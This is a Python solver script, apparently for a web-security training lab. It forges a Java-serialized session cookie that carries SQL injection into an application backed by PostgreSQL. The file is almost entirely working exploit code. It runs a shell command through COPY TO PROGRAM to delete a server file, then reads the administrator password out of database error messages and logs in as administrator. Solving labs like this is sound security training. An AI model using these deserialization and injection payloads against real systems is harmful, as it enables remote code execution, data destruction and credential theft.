import sys
import os
import struct
import base64
import re
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "../.."))
from utils.base import LabSession

lab = LabSession()

# Step 1: build a Java-serialized ProductTemplate with error-based SQL injection.
#
# ProductTemplate (data.productcatalog, serialVersionUID=1L) has one String field: id.
# Its readObject() embeds id directly in:
#   SELECT * FROM products WHERE id = '<id>' LIMIT 1
# PostgreSQL runs as 'postgres' superuser, so we can cast to INT to get
# the target string into the error message.

def make_product_template(id_value: str) -> bytes:
    class_name = b"data.productcatalog.ProductTemplate"
    type_desc  = b"Ljava/lang/String;"
    id_bytes   = id_value.encode("utf-8")

    buf = bytearray()
    buf += b"\xac\xed\x00\x05"                           # magic + stream version
    buf += b"\x73"                                        # TC_OBJECT
    buf += b"\x72"                                        # TC_CLASSDESC
    buf += struct.pack(">H", len(class_name)) + class_name
    buf += struct.pack(">q", 1)                           # serialVersionUID = 1L
    buf += b"\x02"                                        # SC_SERIALIZABLE
    buf += b"\x00\x01"                                    # 1 field
    buf += b"\x4c"                                        # field type 'L' (Object)
    buf += b"\x00\x02" + b"id"                            # field name: "id"
    buf += b"\x74"                                        # TC_STRING (type descriptor)
    buf += struct.pack(">H", len(type_desc)) + type_desc
    buf += b"\x78"                                        # TC_ENDBLOCKDATA
    buf += b"\x70"                                        # TC_NULL (no superclass)
    buf += b"\x74"                                        # TC_STRING (id value)
    buf += struct.pack(">H", len(id_bytes)) + id_bytes
    return bytes(buf)

# Step 1a: delete /home/carlos/morale.txt via PostgreSQL COPY TO PROGRAM (superuser).
# Multi-statement injection: first SELECT ends cleanly, then COPY runs the shell command.
rce_injection = "'; COPY (SELECT '') TO PROGRAM 'rm /home/carlos/morale.txt' --"
rce_payload = make_product_template(rce_injection)
rce_cookie  = base64.b64encode(rce_payload).decode()
lab.info("Sending RCE payload to delete morale.txt...")
lab.get("/", cookies={"session": rce_cookie})  # 500 expected; command runs before error

# Step 1b: extract administrator password via error-based SQL injection.
# CAST to INTEGER forces PostgreSQL to include the string value in its error message.
injection = "' AND 1=CAST((SELECT password FROM users WHERE username='administrator') AS INT)--"
payload = make_product_template(injection)
cookie  = base64.b64encode(payload).decode()

lab.info("Sending gadget chain with error-based SQL injection...")
resp = lab.get("/", cookies={"session": cookie})

match = re.search(r'invalid input syntax for type integer: &quot;([^&]+)&quot;', resp.text)
if not match:
    match = re.search(r"invalid input syntax for type integer: \"([^\"]+)\"", resp.text)
if not match:
    lab.fail(f"Could not extract password from error. Response snippet:\n{resp.text[:1000]}")

admin_password = match.group(1)
lab.info(f"Administrator password: {admin_password}")

# Step 2: log in as administrator
lab.login("administrator", admin_password)
lab.check_solved()
